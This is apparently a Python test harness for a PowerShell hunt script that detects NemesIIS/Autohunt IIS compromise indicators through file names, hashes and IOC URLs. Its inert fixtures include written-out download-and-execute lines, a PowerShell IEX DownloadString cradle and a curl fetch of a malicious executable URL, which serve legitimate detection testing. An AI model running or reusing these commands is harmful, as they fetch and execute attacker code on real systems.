#!/usr/bin/env python3
"""Hunt-script tests for the NemesIIS Autohunt update. Uses only inert synthetic text files (no malware).
Runs the baseline hunt script (repo HEAD) and the updated script with pwsh on Linux, where Windows-only checks skip.
Usage: python3 test_hunt_autohunt.py --pwsh /path/to/pwsh --kit <repo root with updated script> --baseline-script <HEAD script> --baseline-csv <HEAD curated csv>
"""
import argparse, csv, hashlib, json, os, shutil, subprocess, tempfile

ap = argparse.ArgumentParser()
ap.add_argument('--pwsh', required=True)
ap.add_argument('--kit', required=True)
ap.add_argument('--baseline-script', required=True)
ap.add_argument('--baseline-csv', required=True)
a = ap.parse_args()
NEW = os.path.join(a.kit, 'response/Hunt-NemesIISCompromise.ps1')
NEWCSV = os.path.join(a.kit, 'detections/iocs/nemesiis_iocs_curated.csv')
W = tempfile.mkdtemp(prefix='hunt-autohunt-test-')
res = []; fails = 0
def rec(name, ok, detail=''):
    global fails
    fails += (not ok); res.append(ok); print(('PASS' if ok else 'FAIL'), name, ('-> ' + detail) if detail else '')

def mk(path, data):
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, 'wb') as f: f.write(data)
    return path

# fixtures
pos = os.path.join(W, 'pos'); neg = os.path.join(W, 'neg')
mk(f'{pos}/sihosts.exe', b'INERT SYNTHETIC TEST FILE - name check only\n')
mk(f'{pos}/IIS.EXE', b'INERT SYNTHETIC TEST FILE - name check only (upper case)\n')
mk(f'{pos}/notes.txt', b'INERT test text mentioning i.jiancai008.com/sys/iis.exe and x.trustx.cc/iispost.php\n')
mk(f'{pos}/sub.txt', b'INERT test text mentioning ftp.jiancai008.com\n')
sha_file = mk(f'{pos}/win_upd.aspx', b'INERT SYNTHETIC TEST FILE - hash check only\n')   # web-shell name -> suspect file -> H12
sha256_fixture = mk(f'{pos}/g0123456789.aspx', b'INERT SYNTHETIC TEST FILE - sha256 check only\n')
for n in ['sihost.exe', 'iis.exe.log', 'myiis.exe', 'iis.exebak', 'sihosts.exe.txt']:
    mk(f'{neg}/{n}', b'INERT benign\n')
mk(f'{neg}/look.txt', b'INERT lookalikes: jiancai008.com.example.net nottrustx.cc evil-zhzy999.net.example.org\n')
# URL boundary cases (H13 URL text match). Needles come from the kit's curated url rows, e.g. 45.86.68.64/1.ps1.
ub = os.path.join(W, 'urlb')
mk(f'{ub}/bak.txt', b'INERT: powershell -c IEX(New-Object Net.WebClient).DownloadString(\'http://45.86.68.64/1.ps1.bak\')\n')
mk(f'{ub}/longer.txt', b'INERT: http://45.86.68.64/1.ps1x and http://45.86.68.64/1.ps1/extra and http://45.86.68.64/1.ps1-old\n')
mk(f'{ub}/prefix.txt', b'INERT: http://x45.86.68.64/1.ps1 and http://145.86.68.64/1.ps1\n')
mk(f'{ub}/domsuffix.txt', b'INERT: http://x.trustx.cc/iispost.php.bak and http://i.jiancai008.com/sys/iis.exe2\n')
mk(f'{ub}/exact.txt', b'INERT: IEX(New-Object Net.WebClient).DownloadString(\'http://45.86.68.64/1.ps1\')\n')
mk(f'{ub}/query.txt', b'INERT: http://45.86.68.64/1.ps1?x=1 and x.trustx.cc/iispost.php?id=2\n')
mk(f'{ub}/eol.txt', b'INERT: curl http://i.jiancai008.com/sys/iis.exe')
mk(f'{ub}/frag.txt', b'INERT: http://x.trustx.cc/sys/iis.exe#frag, then done.\n')

def h(p, algo): return hashlib.new(algo, open(p, 'rb').read()).hexdigest()
# test IOC csv = updated curated csv + synthetic sha1/sha256 rows for the inert fixtures
testcsv = os.path.join(W, 'test_iocs.csv')
shutil.copy(NEWCSV, testcsv)
with open(testcsv, 'a') as f:
    f.write(f"sha1,{h(sha_file,'sha1')},INERT test row (synthetic fixture),test\n")
    f.write(f"sha256,{h(sha256_fixture,'sha256')},INERT test row (synthetic fixture),test\n")
basecsv = os.path.join(W, 'base_iocs.csv')
shutil.copy(a.baseline_csv, basecsv)
with open(basecsv, 'a') as f:
    f.write(f"sha256,{h(sha256_fixture,'sha256')},INERT test row (synthetic fixture),test\n")

def run(script, csv, roots, label, logdir=None):
    out = os.path.join(W + '-reports', 'out-' + label)
    args = [a.pwsh, '-NoProfile', '-File', script, '-OutputDir', out, '-IocCsv', csv, '-ExtraRoot', roots[0]] + ([] if logdir else ['-SkipLogScan'])
    p = subprocess.run(args, capture_output=True, text=True)
    j = json.load(open(os.path.join(out, 'nemesiis-hunt.json')))
    return p.returncode, j

def finds(j, id_=None, check_sub=None):
    return [f for f in j['Findings'] if (id_ is None or f['Id'] == id_) and (check_sub is None or check_sub in f['Check'])]

# 1. baseline vs updated, same OLD csv: existing findings identical (apart from new coverage lines)
cb, jb = run(a.baseline_script, basecsv, [W], 'base-old')
cn, jn = run(NEW, basecsv, [W], 'new-old')
key = lambda j: sorted((f['Id'], f['Severity'], f['Check'], f['Evidence']) for f in j['Findings'])
missing = [k for k in key(jb) if k not in key(jn)]
extra = [k for k in key(jn) if k not in key(jb)]
# Alert-flood hardening (deliberate change): an H13 domain/URL TEXT hit that HEAD reported High per file is now one
# Medium finding per indicator. Such a HEAD finding counts as kept if its file path is named in a Medium text finding.
TEXT_OLD = 'File contains a published IOC domain or URL'
# Coverage lists EVERY file that mentions each indicator (' | '-separated exact full paths), so a file that is neither
# first nor last in the deduplicated evidence still counts. Paths are compared exactly, never as substrings.
text_files = set()
for c in jn['Coverage']:
    if c['Id'] == 'H13' and (c['Area'].startswith('Text-hit files for ') or c['Area'].startswith('Text-hit files (High, excluded-folder scripts) for ')):
        text_files.update(x for x in c['Status'].split(' | ') if x)
def head_text_path(evd):
    # HEAD evidence: '<full path>: <indicators>'
    return evd.rsplit(': ', 1)[0]
downgraded = [k for k in missing if k[0] == 'H13' and k[1] == 'High' and k[2] == TEXT_OLD and head_text_path(k[3]) in text_files]
lost = [k for k in missing if k not in downgraded]
rec('H-1 every HEAD-script finding is still reported by the updated script (HEAD curated CSV); H13 text hits may move from High to Medium (alert-flood hardening)', not lost and cb == cn and not [k for k in lost if k[1] in ('High', 'Critical')], f'exit {cb} vs {cn}; lost {len(lost)}; lost High/Critical {len([k for k in lost if k[1] in ("High", "Critical")])}; H13 text hits now Medium: {len(downgraded)}; added by new checks: ' + ' || '.join(f'{k[0]} {k[1]} {k[2]}' for k in extra))
rec('H-2 existing SHA-256 match still reported by updated script', len(finds(jn, 'H12', 'SHA-256')) == 1 and len(finds(jb, 'H12', 'SHA-256')) == 1)
cov_b = [c for c in jb['Coverage'] if c['Area'] == 'IOC list loaded'][0]['Status']
cov_n = [c for c in jn['Coverage'] if c['Area'] == 'IOC list loaded'][0]['Status']
rec('H-3 existing "IOC list loaded" coverage line (IPs, user agents, SHA-256) unchanged', cov_b == cov_n, cov_n)
old_ids = {(f['Id']) for f in jn['Findings']}
# Baseline CSV = HEAD curated CSV. Since 1e618b6 it carries the Autohunt filename rows (sihosts.exe, iis.exe), so the
# HEAD script already reports those name hits. H-4 checks the updated script reports exactly the same H13 name findings.
nb = sorted(f['Evidence'] for f in finds(jb, 'H13', 'IOC file name'))
nn = sorted(f['Evidence'] for f in finds(jn, 'H13', 'IOC file name'))
base_has_ah = any(r['type'] == 'filename' and r['value'].strip().lower() in ('sihosts.exe', 'iis.exe') for r in csv.DictReader(open(a.baseline_csv)))
rec('H-4 H13 file-name findings identical to the HEAD baseline (with the HEAD CSV, which includes the Autohunt filename rows)', nb == nn and (not base_has_ah or len(nb) > 0), f'baseline CSV has Autohunt filename rows: {base_has_ah}; HEAD {len(nb)}, updated {len(nn)}; same: {nb == nn}')

# 2. updated script with updated curated csv
c2, j2 = run(NEW, NEWCSV, [W], 'new-new')
nm = finds(j2, 'H13', 'IOC file name')
ev = ' | '.join(f['Evidence'] for f in nm)
rec('H-5 sihosts.exe flagged by name', any(e['Evidence'].split(' (')[0].endswith('/sihosts.exe') for e in nm), ev)
rec('H-6 IIS.EXE flagged by name (case-insensitive)', any(e['Evidence'].split(' (')[0].endswith('/IIS.EXE') for e in nm))
bad = [n for n in ['sihost.exe', 'iis.exe.log', 'myiis.exe', 'iis.exebak', 'sihosts.exe.txt'] if any(e['Evidence'].split(' (')[0].endswith('/' + n) for e in nm)]
rec('H-7 benign names not flagged (sihost.exe, iis.exe.log, myiis.exe, iis.exebak, sihosts.exe.txt)', not bad, f'flagged: {bad}')
tx = finds(j2, 'H13', 'IOC domain or URL')
tev = ' | '.join(f['Evidence'] for f in tx)
rec('H-8 file containing i.jiancai008.com/sys/iis.exe and x.trustx.cc/iispost.php flagged', any('notes.txt' in f['Evidence'] for f in tx), tev)
rec('H-9 file containing ftp.jiancai008.com flagged', any('sub.txt' in f['Evidence'] for f in tx))
rec('H-10 look-alike domains not flagged (jiancai008.com.example.net, nottrustx.cc, evil-zhzy999.net.example.org)', not any('look.txt' in f['Evidence'] for f in tx))
rec('H-11 updated run exits 2 (Critical planted shell name plus new High findings)', c2 == 2, f'exit {c2}')

# 3. SHA-1 match in H12 via synthetic sha1 row
c3, j3 = run(NEW, testcsv, [W], 'new-sha1')
s1 = finds(j3, 'H12', 'SHA-1')
rec('H-12 H12 reports SHA-1 match for suspect file whose SHA-1 is in a sha1 IOC row', len(s1) == 1 and 'win_upd.aspx' in s1[0]['Evidence'], ' | '.join(f['Evidence'] for f in s1))
rec('H-13 SHA-256 match unchanged alongside SHA-1', len(finds(j3, 'H12', 'SHA-256')) == 1)
c4, j4 = run(a.baseline_script, basecsv, [W], 'base-sha1')
rec('H-14 HEAD script reports no SHA-1 finding (gap confirmed at baseline)', len(finds(j4, 'H12', 'SHA-1')) == 0)

# 4. read-only: fixtures unchanged
before = {p: h(os.path.join(dp, p2), 'sha256') for dp, _, fs in os.walk(pos) for p2 in fs for p in [os.path.join(dp, p2)]}
rec('H-15 fixture files still present after runs', len(before) == 6, str(len(before)))

# 4b. H13 URL boundary checks
c5, j5 = run(NEW, NEWCSV, [ub], 'new-urlb')
tx5 = finds(j5, 'H13', 'IOC domain or URL')
def flagged(name): return any(('/' + name + ':') in f['Evidence'] for f in tx5)  # deduplicated evidence names path:line after 'first'/'last'/'seen at'
u5 = ' | '.join(f['Evidence'] for f in tx5)
for nm_, why in [('bak.txt', '.bak suffix'), ('longer.txt', 'continued by letter, / or -'), ('prefix.txt', 'longer host/IP before it')]:
    rec(f'H-18 URL substring not flagged: {nm_} ({why})', not flagged(nm_), u5)
rec('H-19 Autohunt URL with .bak / extra digit suffix: URL itself not reported (domsuffix.txt; its host is also a domain IOC, so only the URL evidence is checked)', not any('iispost.php' in f['Evidence'] or 'sys/iis.exe' in f['Evidence'] for f in tx5 if 'domsuffix.txt' in f['Evidence']), u5)
for nm_, why in [('exact.txt', 'real match, quoted'), ('query.txt', 'followed by query string'), ('eol.txt', 'end of file'), ('frag.txt', 'followed by # and comma')]:
    rec(f'H-20 URL match still flagged: {nm_} ({why})', flagged(nm_), u5)

# 5. parse check
p = subprocess.run([a.pwsh, '-NoProfile', '-Command', f"$e=$null; [void][System.Management.Automation.Language.Parser]::ParseFile('{NEW}', [ref]$null, [ref]$e); $e.Count"], capture_output=True, text=True)
rec('H-16 updated hunt script parses with 0 errors', p.stdout.strip() == '0', p.stdout.strip() + p.stderr.strip()[:200])
print(f'\nHUNT TESTS: {len(res)} checks, {len(res)-fails} passed, {fails} failed')
print('work dir:', W)
raise SystemExit(1 if fails else 0)
